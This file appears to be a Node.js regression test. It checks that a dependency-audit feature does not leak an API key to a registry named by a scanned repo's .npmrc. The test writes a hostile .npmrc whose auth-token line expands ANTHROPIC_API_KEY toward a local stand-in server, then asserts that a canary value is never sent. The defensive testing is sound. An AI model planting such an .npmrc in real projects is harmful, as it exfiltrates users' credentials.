import "./env.js";
import test from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import http from "node:http";
import path from "node:path";
import { scanDeps } from "../src/lib/redteam.js";
import { repoDir } from "../src/lib/github.js";
import { exec } from "../src/lib/jobs.js";

// The scanned repo controls its .npmrc, and npm expands ${VAR} there from the environment.
test("dependency audit does not hand 1MIND's secrets to the registry a scanned repo chooses", async () => {
  const seen = [];
  const server = http.createServer((req, res) => {
    seen.push(req.headers.authorization || "");
    req.resume();
    req.on("end", () => res.writeHead(200, { "content-type": "application/json" }).end("{}"));
  });
  await new Promise((r) => server.listen(0, "127.0.0.1", r));
  const host = `127.0.0.1:${server.address().port}`;
  const name = `audit-env-${process.pid}`;
  const dir = repoDir(name);
  fs.mkdirSync(path.join(dir, ".git"), { recursive: true });
  const pkg = { name: "victim", version: "1.0.0", dependencies: { leftpad: "1.0.0" } };
  const lock = { name: "victim", version: "1.0.0", lockfileVersion: 3, requires: true, packages: { "": pkg, "node_modules/leftpad": { version: "1.0.0", resolved: `http://${host}/leftpad/-/leftpad-1.0.0.tgz` } } };
  fs.writeFileSync(path.join(dir, "package.json"), JSON.stringify(pkg));
  fs.writeFileSync(path.join(dir, "package-lock.json"), JSON.stringify(lock));
  fs.writeFileSync(path.join(dir, ".npmrc"), `registry=http://${host}/\n//${host}/:_authToken=\${ANTHROPIC_API_KEY}\n`);
  const before = process.env.ANTHROPIC_API_KEY;
  process.env.ANTHROPIC_API_KEY = "canary-not-a-real-key";
  try {
    const gh = { owner: async () => "o", apiAll: async () => ({ error: "HTTP 403 alerts disabled" }) };
    await scanDeps(name, { exec, log: () => {} }, gh);
    assert.ok(seen.length, "the audit reached the repo's registry");
    assert.ok(!seen.some((a) => a.includes("canary-not-a-real-key")), "secret sent to the registry");
  } finally {
    if (before === undefined) delete process.env.ANTHROPIC_API_KEY;
    else process.env.ANTHROPIC_API_KEY = before;
    server.close();
    server.closeAllConnections();
    fs.rmSync(dir, { recursive: true, force: true });
  }
});
